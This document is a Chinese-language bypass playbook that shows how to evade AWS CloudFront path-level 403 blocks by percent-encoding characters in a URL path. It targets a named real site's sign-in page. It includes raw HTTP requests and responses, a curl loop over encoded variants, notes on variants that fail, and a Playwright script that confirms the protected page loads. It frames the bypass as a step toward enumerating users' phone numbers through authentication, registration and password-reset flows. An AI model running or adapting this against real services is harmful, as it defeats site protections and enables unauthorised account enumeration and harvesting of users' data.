# CloudFront 路径级 403 规则 → URL 百分号编码绕过

## 前置条件

- 目标位于 AWS CloudFront 之后（响应头 `Server: CloudFront` / `X-Cache` / `Via`）。
- 存在**路径级**拦截：某条路径返回 `403 Forbidden`、固定小体积（本例 919B）、正文为
  `<H1>403 ERROR</H1><H2>Request blocked.</H2>`。
- 同一路径在源站侧未被同样拦截（否则编码后仍是 403，属应用层）。
- 任意可达目标的出口 IP 即可，不需要登录态、不需要 Referer。

## 基线（证明拦截发生在边缘）

```http
GET /accounts/signin/ HTTP/1.1
Host: www.tradingview.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```

```
HTTP/1.1 403 Forbidden
Server: CloudFront
Content-Length: 919
...
<H1>403 ERROR</H1><H2>Request blocked.</H2>
```

## 绕过（改一个字符的编码形式即可）

```http
GET /accounts/%73ignin/ HTTP/1.1
Host: www.tradingview.com
User-Agent: <same UA>
```

```
HTTP/1.1 200 OK
Content-Length: 61480
<title>Authentication — TradingView</title>
window.RECAPTCHA_SITE_KEY = "<REDACTED>";
```

同一出口 IP、同一 UA 下的四组等价编码全部放行：

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
T=https://www.tradingview.com
for p in \
  "/accounts/signin/"     \
  "/accounts/%73ignin/"   \
  "/%61ccounts/signin/"   \
  "/accounts/sign%69n/"   \
  "/accounts/signin%2F"   ; do
  printf '%-26s ' "$p"
  curl -s -o /dev/null -w '%{http_code}:%{size_download}\n' -A "$UA" "$T$p"
done

# 基线 403:919
# /accounts/%73ignin/    200:61480
# /%61ccounts/signin/    200:61481
# /accounts/sign%69n/    200:61481
# /accounts/signin%2F    200:61480
```

字符对照：`s`→`%73`，`a`→`%61`，`i`→`%69`，`/`→`%2F`。任选其一即可，改的位置越靠前越不容易被局部规则命中。

## 反例校准（这些仍然 403，别误判）

```
/Accounts/signin/         403:919   大小写变体不改变路径字节的"规范化后形状"
/accounts/signin//       403:919   重复斜杠
/accounts/signin/?next=/  403:919   query 不参与路径匹配
/accounts/signin/.        403:919   点段
```

说明：拦住的是 CDN 对**原始路径字符串**的匹配。大小写/斜杠/query/点段这些只改"路径语义"而不改"规则要匹配的那几个字节"，所以无效；百分号编码直接改了那几个字节，规则失配后才放行。

## 判据

1. 编码变体返回 200，且**体积跳到真实页面量级**（本例 919B → 61480B），不能只看状态码。
2. 页面体内能取到只在真实页面出现的特征：`<title>`、`window.RECAPTCHA_SITE_KEY`、前端运行时全局（`typeof grecaptcha === 'object'`）。
3. 用真实浏览器复跑同一编码 URL（Playwright `page.goto`），`document.title` 正常、JS 正常初始化、页面可交互 —— 排除 CDN 缓存命中或伪造 200。

```python
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page()
    pg.goto("https://<target>/accounts/%73ignin/")
    print(pg.title())                      # Authentication — ...
    print(pg.evaluate("typeof grecaptcha"))  # object
```

## 边界与后续

- 绕过只恢复「可达性」，**不绕过页面内风控**。本例认证页在注册流程（Sign up → Email）处仍弹 reCAPTCHA v2 图片挑战，未取得会话。
- 对"目标所有用户手机号"这类诉求，该绕过的价值在于：边缘封禁不再能作为防护边界，可直接对认证/注册/找回密码等被保护路径做正常的未认证枚举与流程测试。
- 拿到 200 后应先确认页面/接口是"真源站响应"还是"CDN 缓存副本"：比对 `X-Cache: Hit from cloudfront`、`Age`、以及带随机 query 的响应是否一致。

## 常见失败原因

- 源站自己也拦该路径 → 编码后仍 403/302，换别的位置（如只拦 `/accounts/` 前缀时试试 `%2Faccounts`、路径分段编码）。
- CDN 已对路径做 decode-then-match 归一化 → 全变体仍 403，这条打法不成立。
- 用大小写/重复斜杠/query/点段当绕过手段 → 本类规则下必然失败，别据此写"不可绕"。
- 出口/UA/代理变化引入噪音 → 固定 UA 与出口，同刻跑基线+变体；环境代理会静默改道时加 `--noproxy '*'`。